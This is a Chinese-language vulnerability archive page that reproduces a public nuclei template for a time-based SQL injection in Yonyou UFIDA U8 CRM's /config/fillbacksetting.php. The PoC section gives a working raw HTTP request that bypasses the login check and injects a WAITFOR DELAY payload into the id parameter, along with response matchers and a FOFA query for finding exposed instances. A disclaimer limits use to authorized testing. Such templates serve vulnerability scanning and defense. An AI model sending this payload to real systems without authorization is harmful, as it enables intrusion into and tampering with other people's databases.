---
title: 'yonyou-u8-crm-tb-sqli: UFIDA U8 CRM fillbacksetting.php - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: yonyou-u8-crm-tb-sqli
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-u8-crm-tb-sqli.yaml
biupoc_url: https://poc.biu.life/ti/GYoc1_Ii2dqhUxuz_m_IVvt_uZsQ7FsuZX07i_k9jZDgyKVhZehbesp7ZLt0l23mt0x1oEq4ILbpkKfd5Ismxx_qOvLv6RILquN__Wu5MILokIgdUFOvH_VxAwWLNlc
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-u8-crm-tb-sqli.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-u8-crm-sqli.yaml
- https://viz.greynoise.io/tags/yonyou-ufida-u8-crm-fillbacksetting-php-sql-injection-attempt
- https://wiki.tntsec.com/docs/bug/oa/%E7%94%A8%E5%8F%8B/%E7%94%A8%E5%8F%8BU8_%20CRM%E5%AD%98%E5%9C%A8relobjreportlist.php%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://github.com/Nriver/wy876-POC
- https://www.greynoise.io/resources/noiseletter-march-2025
---

# yonyou-u8-crm-tb-sqli: UFIDA U8 CRM fillbacksetting.php - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GYoc1_Ii2dqhUxuz_m_IVvt_uZsQ7FsuZX07i_k9jZDgyKVhZehbesp7ZLt0l23mt0x1oEq4ILbpkKfd5Ismxx_qOvLv6RILquN__Wu5MILokIgdUFOvH_VxAwWLNlc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：yonyou-u8-crm-tb-sqli
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

UFIDA U8-CRM system /config/fillbacksetting.php contains an SQL injection vulnerability, which allows attackers to manipulate the database through maliciously constructed SQL statements, resulting in data leaks, tampering or destruction, and seriously threatening system security.

## PoC

```yaml
id: yonyou-u8-crm-tb-sqli

info:
  name: UFIDA U8 CRM fillbacksetting.php - SQL Injection
  author: s4e-io
  severity: high
  description: |
    UFIDA U8-CRM system /config/fillbacksetting.php contains an SQL injection vulnerability, which allows attackers to manipulate the database through maliciously constructed SQL statements, resulting in data leaks, tampering or destruction, and seriously threatening system security.
  reference:
    - https://github.com/wy876/POC/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-CRM%E7%B3%BB%E7%BB%9Ffillbacksetting.php%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    fofa-query: title="用友U8CRM"
  tags: yonyou,u8-crm,sqli,vuln

http:
  - raw:
      - |
        @timeout: 20s
        GET /config/fillbacksetting.php?DontCheckLogin=1&action=delete&id=-99;WAITFOR+DELAY+'0:0:6'-- HTTP/1.1
        Host: {{Hostname}}
        Cookie: PHPSESSID=bgsesstimeout-;

    matchers:
      - type: dsl
        dsl:
          - 'duration>=6'
          - 'contains(body, "{\"success\":true}")'
          - 'status_code == 200'
        condition: and
# digest: 4a0a00473045022100a81909878e7c725fc08b3abb12e6d1fab618463960d0ae863e631016aa077e26022008975d5a97edf3e9374e2397a3225d134176fe6c241fa4139db76d6271d98f1e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_yonyou-u8-crm-tb-sqli-ufida-u8-crm-fillbacksetting-php-sql-injection.yaml`](../../pocs/2025/2025_yonyou-u8-crm-tb-sqli-ufida-u8-crm-fillbacksetting-php-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-u8-crm-tb-sqli.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-u8-crm-tb-sqli.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-u8-crm-sqli.yaml
- https://viz.greynoise.io/tags/yonyou-ufida-u8-crm-fillbacksetting-php-sql-injection-attempt
- https://wiki.tntsec.com/docs/bug/oa/%E7%94%A8%E5%8F%8B/%E7%94%A8%E5%8F%8BU8_%20CRM%E5%AD%98%E5%9C%A8relobjreportlist.php%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://github.com/Nriver/wy876-POC
- https://www.greynoise.io/resources/noiseletter-march-2025
